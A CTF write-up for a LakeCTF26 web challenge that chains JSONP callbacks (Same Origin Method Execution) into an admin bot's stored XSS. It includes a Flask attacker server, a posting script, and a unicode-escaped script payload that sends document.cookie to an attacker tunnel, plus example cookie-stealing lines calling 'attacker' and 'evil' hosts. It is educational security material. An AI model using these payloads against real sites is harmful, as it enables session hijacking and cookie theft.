This chall is from LakeCTF26, author @jor1an. Finally a CTF with a writeup comp again, been waiting a while lol. I'm writing this with the hope that even relative beginners can follow along, and well, that's why it ended up this long lol

<div style="text-align: center;">
  <video src="https://media.tenor.com/GkkSj_sMGQcAAAPo/alexswrld-alexswrid.mp4" width="200" autoplay loop muted playsinline></video>
</div>

Let's gooo

TL;DR: this is a Same Origin Method Execution that abuses a JSONP endpoint as a method-call primitive. We can't get the bot to issue a malicious POST for us. So instead we make the bot click its own submit button: `compile` gets past the regex, `setRangeText` and `stepUp` fill `title` and `date`, `firstElementChild.remove` twice forces `unsafe`, then `click` submits. All of that happens programmatically.

![[Pasted image 20261203091213.png]]

The first page we see is basically like a blog editor where you can put a title, a date, and a text-area that takes raw HTML. The unique thing here is we get to pick the CSP we want

![[Pasted image 20261203094013.png]]

Of all the options given, the most interesting one is `unsafe-inline`cause that's the one that would let us do so much more. But from the UI it's blocked. So let's check whether it's blocked only in the UI, or on the server too.

![[Pasted image 20261204100124.png]]

we can tried removing the UI blocker (`disabled`) using DevTools since the page is running in our browser, we can always edit it. So if the blocking logic only lives there, we can bypass it and use `unsafe-inline`

![[Pasted image 20261203111745.png]]

![[Pasted image 20261203112507.png]]

Nice try, lol. After I managed to bypass the UI block and send the request, we get a popup "not allowed for non-admin users". And yeah checking the provided source, `csp: unsafe` requires `isAdmin` to be true

So let's read `isAdmin()` and see how it actually works maybe there's a logic flaw in there.

![[Pasted image 20261203113417.png]]

it's literally just `return req.cookies.flag === FLAG;`. It requires the FLAG to bypass and well, we can't, cause if we had the flag the chall would already be solved, lol.

OK so I remember: besides the chall source, the author also gives us the bot config. Maybe the bot is the one carrying the flag in its cookie. Let's find out

![[Pasted image 20261203113959.png]]

Confirmed: the bot is the one carrying the flag. It'll visit any http/https URL we give it. And the most interesting part is `httpOnly: false` so if we can get code execution on that origin and read `document.cookie`, we WIN.

OK, so the bot can pick `unsafe-inline` & visit any http/https URL. But even if the bot visits our server, we can't:

1. read the flag with `document.cookie` while it's on our site, it won't be there, since the cookie is only set for `challengeOrigin`
2. tell the bot to send a `POST` with `csp=unsafe-inline` we can't, because with `sameSite: Lax` the flag cookie isn't attached to a cross-site `POST`, so `isAdmin` would be false anyway
3. And even without the same-site policy, SOP still stands in the way: `POST /` needs `Content-Type: application/json`, which makes it classify as a non-simple request. The browser handles those by sending a preflight first, and only sends the real request if the response carries the right CORS headers. We don't have those, so the request never goes out.

![[Pasted image 20261203123739.png]]

![[Pasted image 20261203123810.png]]

So what can we do now? If we look at /render/:id, it only checks whether the id is valid nothing about who owns it and the html is unescaped (<%- html %>). So we can abuse this to get our XSS reflected. And We're the ones who have to create the post, remember we can't tell the bot to post it, but we can tell the bot to visit /render/:id, so our reflected HTML ends up rendered in the bot's browser.  
  
Which is also why the only CSP we can pick is script-src 'self' , script-src 'none' is useless, it can't run any script at all. So whatever we load has to be same-origin, which means we need to find something on that origin we can abuse.

OK, now it's time to hunt for a gadget. Later, when we post the raw HTML, the way we load code will be using `script src`, which expects real JS code, otherwise it's a `SyntaxError`. And since we can only use `script-src 'self'`, let's list the same-origin routes we can use

| Path                    | Contains        | Result        |
| ----------------------- | --------------- | ------------- |
| `/`                     | HTML , CSS , JS | `SyntaxError` |
| `/render/:id`           | HTML , CSS      | `SyntaxError` |
| `/style.css`            | CSS             | `SyntaxError` |
| `/favicon.svg`          | SVG             | `SyntaxError` |
| `/jsonp/:id?callback=X` | JavaScript      | `Succeed`     |

> [!note]- JSONP 101 - wait, why am I saying JSONP returns JavaScript, and why is that dangerous anyway?
>
> Short history: JSONP it's the old way for reading data from another site the thing CORS handles now.
>
> Back then, say you run a blog and want a "latest tweets" sidebar. Your page is on `myblog.com`, the tweet data lives on `api.twitter.com`. You can't just `fetch` it straight from `myblog.com` to `api.twitter.com` and read the response.
> 
>  The request goes out, but the response stays unreadable, because SOP (same-origin policy) forbids it.
>
> Then JSONP showed up to solve exactly that :
>
> ```js
> // A - myblog.com
> function showTweets(tweets) {
>   sidebar.textContent = tweets[0].text;   
> }
> // from myblog.com make request to the api to get the latest tweets
> <script src="https://api.twitter.com/latest?callback=showTweets"></script>
> ```
>
> ```js
> // B — api.twitter.com
> app.get("/latest", (req, res) => {
>   const cb = req.query.callback;                      // "showTweets"
>   const tweets = [{ text: "hello" }];
>   res.send(cb + "(" + JSON.stringify(tweets) + ")");
> });
> ```
>
> ```
> response body: showTweets([{"text":"hello"}])
> ```
>
> ```js
> // <script src> receives this as its response - it's valid JS, so it runs it
> showTweets([{ "text": "hello" }]);
> // → the showTweets we defined runs, tweets = [{ text: "hello" }]
> ```
>
>  the example above can be exploited. Let's trace it: our blog (`myblog.com`) defines which function it wants to use, and the API takes that name and passes the data into it as the argument.
>
> But if `api.twitter.com` is compromised, the attacker can slip in `showTweets(); fetch('//evil/?' + document.cookie)` instead. Why does that work? Because that's what SOP allows you're allowed to load code from anywhere; it just won't let you read the response.
>
> Since the response is loaded and executed as code, and we have no way to control it, that's exactly why JSONP got deprecated replaced by CORS, which uses an allowlist header: the server declares who may read the response, so it never has to return JS

![[Pasted image 20261203211412.png]]

If you read the JSONP 101 dropdown above, the `/jsonp/:id` route in `index.js` plays the same role as `api.twitter.com/latest`, the route that receives the callback request and uses it to wrap the data into a function call. The difference: it validates the callback against `^[\w.]+$` first.

And the data here is the post object. `res.jsonp(post)` serializes it and drops it inside the callback(), so the response :

``` javascript
typeof callback === 'function' && callback({"title":"…","csp":"…","html":"…","id":"…"})
```

OK, confirmed: we can use this `/jsonp/:id` route to get a function call, as long as the callback fits `^[\w.]+$` and everything stays same-origin. After that, we can send the bot to `/render/:id` and have it load in the bot's browser.

![[Pasted image 20261204092652.png]]

Before we continue, let's define the environment.  
  
The JSONP script executes inside whatever document loaded it, and in our case that's post.ejs, served through /render/:id. So when the response calls callback({...}), that name is resolved against this page's window. If it isn't defined here, it can't be called. And yeah, if you look at `post.ejs`, it's only static HTML and CSS: no button, no form, nothing that triggers anything. So there's nothing we can use as a callback.

And there's one more thing: JSONP can point at another document, not just the one that loads it, but that document has to be live when the JSONP runs. And with `script-src 'self'`, it has to be same-origin too

So when we later send the bot to `/render/:id`, we need a way to get hold of another live document, and it has to be same-origin, of course.

![[Pasted image 20261204081613.png]]

After spending some time googling around same-origin attacks, I finally found this research from Ben Hayak: SOME (Same Origin Method Execution). For the full explanation, you can download it [here](https://blackhat.com/docs/eu-14/materials/eu-14-Hayak-Same-Origin-Method-Execution-Exploiting-A-Callback-For-Same-Origin-Policy-Bypass-wp.pdf "https://blackhat.com/docs/eu-14/materials/eu-14-Hayak-Same-Origin-Method-Execution-Exploiting-A-Callback-For-Same-Origin-Policy-Bypass-wp.pdf") if you want. That paper gave us most of the insights we needed to solve this chall.

## SOME (Same Origin Method Execution)

SOME (Same Origin Method Execution) is an attack that takes advantage of SOP (Same
Origin Policy) by abusing the concept of callbacks. It does so in order to execute
scripting methods across various windows/contexts of the same-origin, thus executing an
arbitrary flow of unwanted actions on a trusted site on behalf of users as a consequence.

Same Origin Policy mechanism will allow an evaluation of a script from one or the
other document belonging to the same origin (e.g. domain, protocol, port). Due to said
same origin, the Same Origin Policy will not restrict access to either document's DOM.
In other words, a web-page can access properties and evaluate methods belonging to the
DOM of a different page of the same origin.

Let's understand Ben Hayak's SOME attack flow first, because from it we can find a way to get hold of another live document, same-origin, and refer to it

![[Pasted image 20261204131143.png]]

For a better understanding of the SOME attack flow, let's visualize it

let me define a few terms I'll use a lot while explaining, so it's easier to follow
- opener = the window that called `window.open()`
- popup = the window that `window.open()` created

1 The bot visits our URL, and that page opens a new window pointing at something that can load the callback

![[Pasted image 20261204143558.png]]

2 The popup and its opener are still on different origins. We need them same-origin, so the callback can reach into MAIN's live document

![[Pasted image 20261204144214.png]]

> [!note]- What's the problem if the popup and opener are on different origins?
> Every window carries the origin of the document currently inside it, and every time one window tries to read from, or act on, another window, the browser compares the two origins first. If they differ, the access throws `SecurityError`.
>
> The check isn't done once when the windows are created, it runs on every access, and it's symmetric: the popup can't touch the opener, and the opener can't touch the popup either.
>
> That's why the two have to end up same-origin, otherwise the reference exists but is useless.

3.After `window.open()`, the attacker page has to redirect MAIN to `challorigin` with `location.href`, so the opener and the popup end up on the same origin. That's needed so the popup can drive `opener`

![[Pasted image 20261204152222.png]]

> [!note]- Why the popup still can drive the opener after the redirect?
> When we call `window.open()`, we're asking the browser to create a new browsing context, and the relationship between opener and popup lives at the tab level. As long as that tab isn't destroyed, the relationship stays.
>
> There's a second thing: the handle. The opener has a handle it can use to control the popup, and that one lives in the JS heap. The JS heap belongs to a document, so a redirect wipes it.
>
> The popup also has a handle back to the opener, but that one is stored by the browser, not in the JS heap, so it survives the redirect.
>
> Why does the popup's handle have to be stored in the browser? Take a feature we've all used: Google OAuth. It opens a popup, you log in in there, and after login succeeds it redirects to the app. At that point the popup still has to tell the app that login is done, so its handle back to the opener has to still exist, otherwise it can't send that notification. And the notification is what finishes the main page, which has been sitting there saying 'waiting for login' the whole time
>
> Back to our case: here the opener is the one that gets redirected, and that's fine, we just have to drive it from the popup

Let's do a bit of recall: why did we need SOME at all? Because our JSONP can only loads from `/render/:id`, and the page rendered there is `post.ejs`. The callback that JSONP needs has to be a live document, and before this we were stuck, since the only live document was `post.ejs`, and there's nothing to trigger there: no button we can click, no feature that does anything.

Now, with the opener-popup relation, we can open `/render/:id` in the popup, so the JSONP runs there, and let the opener load a same-origin page that actually has the gadget we can use.

OK, now let's go find the page with the gadget on it. After reading `favicon.svg`, `style.css`, `error.ejs` and `index.ejs`, only `index.ejs` has a real chance of holding a gadget. The rest are static HTML , CSS, SVG

![[Pasted image 20261205115532.png]]

Finally, our first gadget. We can't make the bot type into the form, and we can't assign anything like `title.value = ...`, because all we control is a callback name.

So what's our first gadget? It's the submit button, and the way to trigger it is the `.click()` method

![[Pasted image 20261204202338.png]]

As you can read in the MDN docs above, `click()` simulates a mouse click on an element. So when we trigger it on the submit button, it's like clicking it for real, which is exactly what we need

So we can use this to make the bot post the form, with no POST request coming from us at all, because the bot clicks the button itself

OK, but how do we get a JSONP callback to point at that `click`? The answer is `opener.form.lastElementChild.click()`

> [!note]- Where does `opener.form.lastElementChild.click()` come from?
> Remember the popup-opener relation: the popup loads our JSONP callback and holds a live reference to its opener, and since both are same-origin, the popup can actually access it. All we have to do is point that opener at the index page, where the form lives. From there it's basically normal DOM traversal, just starting from `opener` instead of `document`: `opener.form` gets us the form, and since the button is the form's last element, `opener.form.lastElementChild` gets us the button. A final `.click()` triggers it, as we already discussed 
> 
> 
> 

![[Pasted image 20261205121631.png]]

Now we know how to trigger the submit button, but there's a problem: `title`, `date` and `html` are all `required`, so an empty form never submits, and `csp` has to end up as `unsafe`, since the bot is the one that actually has that option. So we can't just trigger it right away.

OK, let's figure out how to fill each field, since all we can do is call a function. No typing, no `=` assignment. So we have four fields to fill:

- `title`
- `date`
- `csp`
- `html`
### Getting text into the title

![[Pasted image 20261205122516.png]]

After reading the MDN docs for `HTMLInputElement` for a while, I finally found a method we can use: `setRangeText`. Let's dive into why it works

![[Pasted image 20261204210233.png]]

This works for putting text into the title input because `setRangeText` takes a string in `replacement` and inserts it, and remember our JSONP callback's argument is fixed: it's always the post object. That's fine here, since only one argument is required and the rest are optional. But one problem is left: what we actually pass is a post object, not a string.
#### String coercion
![[Pasted image 20261204210638.png]]

Lucky for us, JS converts it instead of throwing. When a string is needed, it's first looks for a method called `[Symbol.toPrimitive]` on the object. That's a built-in symbol whose only job is to answer 'how should I turn into a primitive?'. If an object defines it, JS calls it first. Our post object doesn't define it, so that lookup fails and JS falls back to `toString()`, where `Object.prototype.toString()` returns the string `"[object Object]"`

![[Pasted image 20261204212225.png]]

### Filling the date

![[Pasted image 20261204213123.png]]

![[Pasted image 20261204215800.png]]

`stepUp()` is our method for filling the date with just a function call. Let's dive deeper.

The method moves the value forward by `step * n`. `step` is how big each jump is, and it depends on the input type: one day for `date`, one week for `week`, 60 seconds for `time`. `n` is how many jumps to take, so a `date` input with `n = 88` means 88 days forward.

If you read the MDN docs above, even calling it with no argument works, since everything falls back to defaults: `n` defaults to 1, and in our case the input type is `date`, so the step default is one day and `step * n` is just a number of days forward.

Days from where, though? From the step base. If it isn't defined, MDN says it defaults to `0`, and zero here refers to the start of the Unix epoch, 1970-01-01.

But if we use this method, we hit a problem similar to the one with `setRangeText`: our JSONP endpoint already fixes the argument to the post object. So what we feed into `stepUp()` is that object, while `stepUp()` expects a number
#### Number coercion

![[Pasted image 20261204214153.png]]

This is the same trick as `setRangeText`, only the type is different. `stepUp()` wants a number, so this time we get number coercion. MDN puts it in one line: an object is turned into a primitive by trying `[Symbol.toPrimitive]()`, then `valueOf()`, then `toString()`, and that primitive is then converted into a number.

One thing we need to understand first: what's a primitive? It's one of the basic values, a string, a number, a boolean, `null`, `undefined`, a symbol or a bigint, basically anything that isn't an object.

So our post object has no `[Symbol.toPrimitive]`, and that step is skipped. Then `valueOf()` runs, which is supposed to return the value the object represents, like a `Date` handing back a timestamp. We never set that up, so the default returns the object itself, and an object isn't a primitive, so that result is rejected. `toString()` finally gives us a string, `"[object Object]"`, which is a primitive, so it's kept. Then that string is converted to a number, fails, and becomes `NaN`. In practice `stepUp(NaN)` behaves like `stepUp(0)`.

Which is fine for us: on an empty date input, `stepUp(0)` still fills in a valid date, so `required` is satisfied.

![[Pasted image 20261204213628.png]]

### Making the bot pick the 'unsafe' CSP

My first observation was that the default CSP option looks like it's whichever one comes first in DOM order :

![[Pasted image 20261205134049.png]]

So I ran a small experiment in the DOM. Removing option 1 moved the default to option 2. Removing option 2 left the default on option 1. Removing both left nothing selected, until I also removed `disabled` from option 3.

From that little experiment, we already know how to land the default on `unsafe`. And remember, all of this runs against the bot, which is admin, so option 3 won't be `disabled` when it loads the page

So all we have to do is `opener.csp.firstElementChild.remove`, twice, so `unsafe` ends up as the only option left, and gets selected

> [!note]- You can read the HTML spec if you want
> I didn't read this documentation while solving. But while writing the writeup I got curious whether it existed, and turns out it does. So if you want, you can read it here: https://html.spec.whatwg.org/multipage/form-elements.html#the-select-element
>
> ![[Pasted image 20261204223153.png]]
>
> `lastSelectedOption` is whatever is currently selected.
> `firstEnabledOption` is the first option in DOM order that isn't disabled, kept as a fallback.

### Filling the HTML

![[Pasted image 20261204224800.png]]

We can see in `index.ejs` that the html can also be filled from the query param, not just by typing into the textarea

So instead of writing into the field, we can put the payload in during the popup-opener setup, specifically at the redirect step that gets us same-origin. Instead of a bare `location.href = "https://challorigin/"`, we use `location.href = "https://challorigin/?html=paload"`

![[Pasted image 20261204225431.png]]

![[Pasted image 20261204225516.png]]

But it's not that easy lol. There's a `checkHtml` that checks our html field and blocks anything that looks unsafe, and the regex uses the `/i` flag, so it's case-insensitive: casing tricks like `ScRiPt` are dead

![[Pasted image 20261205170535.png]]

In JS, wrapping text in slashes is how you build a regex. `var test_regex = /test/` gives us an object, and its constructor is `RegExp`. Both slashes are required: write only the opening one (`var test_no_regex = /test`) and you get `SyntaxError: Invalid regular expression: missing /`.

Back to our challenge: `HTML_UNSAFE_RE` is assigned with `/.../`, so it's a `RegExp` object. And because it's an object, it comes with methods. Let's see which method we can abuse.

![[Pasted image 20261205165736.png]]

After digging through the `RegExp` methods in the MDN docs, I finally found one we can use. See the note in the docs: using `compile()` causes the otherwise immutable regex `source` and `flags` to become mutable. Which means it turns something that isn't supposed to change into something that can, and that's exactly what we need to get our payload through.

![[Pasted image 20261205165926.png]]

Let's run the example from the docs in the console.

![[Pasted image 20261205170857.png]]

What I just ran in the console confirms it: `/foo/gi` became `/new foo/g` on the same object. So `compile()` is something we can use to mutate `HTML_UNSAFE_RE`

And again, like in the earlier stages, the argument we pass is the post object, because `res.jsonp` wraps it in the callback. `compile()` expects a string, but we already covered that above: JS has a string coercion mechanism for objects.

![[Pasted image 20261205171647.png]]

PROOFED. Even the `/i` flag is gone, since `compile(source, flags)` only keeps the flags you give it. We only fill the first argument, with the post object, and leave `flags` undefined, so the regex ends up with no flags at all: `/[object Object]/`

## Putting it together - Exploit

### 1. Create a post (any content)

![[Pasted image 20261205200007.png]]

So why is the first step creating a post with any content? Because our payload will use the JSONP endpoint, and that endpoint is `/jsonp/:id`, so it needs an id. The id just has to exist, and what's inside the post doesn't matter. So the simplest move is creating any post and grabbing its id

### 2. Build the post that holds our JSONP

The second step is creating the post that will load our JSONP scripts, which are what actually drive the opener later.

#### step2.py

``` python
import json, urllib.request
post_id = "553863c7-211d-4f4f-ab35-8ae48101daf2"
callbacks = [
    "opener.HTML_UNSAFE_RE.compile",
    "opener.title.setRangeText",
    "opener.date.stepUp",
    "opener.csp.firstElementChild.remove",
    "opener.csp.firstElementChild.remove",
    "opener.form.lastElementChild.click",
]

html = '<link rel="stylesheet" href="https://calm-marilyn-def-final.trycloudflare.com/holdon.css">'
html += "".join(f'<script src="/jsonp/{id}?callback={c}"></script>' for c in callbacks)
body = json.dumps({"title": "x", "csp": "self", "date": "2026-12-05", "html": html}).encode()

req = urllib.request.Request("https://something-c947eddbf0c4.i02.inst.lakechalls.ch",data=body, headers={
    "Content-Type": "application/json"})
```

> [!note]- Why send the POST from Python instead of posting from the page?
> Because the page runs `checkHtml`, and our html is full of `<script>`. That check is client-side, though, while the server's `POST /` route doesn't care about it at all. So for a post we create ourselves, we can just POST to `/` directly and skip the form.
>
> Which is exactly what we can't do for the bot's post. We can't make the bot send a POST request directly.

> [!note]- Why does the payload start with a CSS request?
> Because of timing. The bot lands on our page, we call `window.open()` pointing at `/render/:id` to load the JSONP, and at the same time we redirect the opener to `challorigin` so the same-origin condition is met. Both happen at once, so the JSONP can load while the opener is still mid-redirect and the origins don't match yet.
>
> The solution is a stylesheet, because the HTML spec says a `<script>` must not execute while a stylesheet before it is still loading. So we request our CSS first, the server holds that response for a second or two, and by then the redirect is done, which means both sides are finally same-origin and the scripts are safe to run.

### 3. Setting up the attacker server

#### Server.py

``` python
from flask import Flask, request
from urllib.parse import quote
import time

app = Flask(__name__)
post_id = "bb7070a3-ac87-425b-a0ba-e5b895c91891"
chall = "https://something-c947eddbf0c4.i02.inst.lakechalls.ch"

paload = r"""<SCRIPT>\u006C\u006F\u0063\u0061\u0074\u0069\u006F\u006E.\u0068\u0072\u0065\u0066="\u0068\u0074\u0074\u0070\u0073\u003A\u002F\u002F\u0063\u0061\u006C\u006D\u002D\u006D\u0061\u0072\u0069\u006C\u0079\u006E\u002D\u0064\u0065\u0066\u002D\u0066\u0069\u006E\u0061\u006C\u002E\u0074\u0072\u0079\u0063\u006C\u006F\u0075\u0064\u0066\u006C\u0061\u0072\u0065\u002E\u0063\u006F\u006D\u002F\u0066\u006C\u0061\u0067\u003F\u0063\u003D"+\u0064\u006F\u0063\u0075\u006D\u0065\u006E\u0074.\u0063\u006F\u006F\u006B\u0069\u0065</SCRIPT>"""

finishing = f"{chall}/?html={quote(paload, safe='')}"

@app.get("/")
def index():
    return f"""<script>
      window.open("{chall}/render/{post_id}");
      location = "{finishing}";
    </script>"""

@app.get("/holdon.css")
def hold():
    time.sleep(2)
    return "hold", 200, {"Content-Type": "text/css"}

@app.get("/flag")
def flag():
    print("flag :", request.args.get("c"))
    return "ok"

app.run(port=8000)
```

server.py logic is simple tho . Route `/` is what the bot hits first when it visits our URL, and it's where we immediately set up the popup-opener relation. `/holdon.css` just pauses for two seconds, so the JSONP doesn't load before the redirect finishes.

The interesting part is why we still escape the payload when the regex is already `[object Object]`

<SCRIPT>location.href="[https://attacker/flag?c=](https://attacker/flag?c= "https://attacker/flag?c=")"+document.cookie</SCRIPT>
``` javascript
<SCRIPT>location.href="https://attacker/flag?c="+document.cookie</SCRIPT>
```

Some characters in the script we want to inject still match the mutated regex: `o`, `b`, `j`, `e`, `c`, `t`, a space, and a capital `O`. `location` has `o`, `c`, `t`; `document` has `o`, `c`, `t`, `e`;

So we need a way to make the payload get past the regex while JS still understands it once the script runs. The answer is unicode escapes, which JS decodes back for us. You can google it if you want to go deeper.

### FLAAGGG

![[Pasted image 20261205214306.png]]

Chain all three steps together and you'll get the flag

## Closing

<div style="text-align: center;">
  <video src="https://media.tenor.com/VSDIGRkHoeQAAAPo/monkey-monkey-bike.mp4" width="200" autoplay loop muted playsinline></video>
</div>

This challenge was really good, I enjoyed it so much that it turned into a writeup this long. Thanks @jor1an for the chall. Hopefully this writeup is easy to follow, and if you spot anything technically wrong, please tell me, I'd be happy to know


see you on the next writeup.



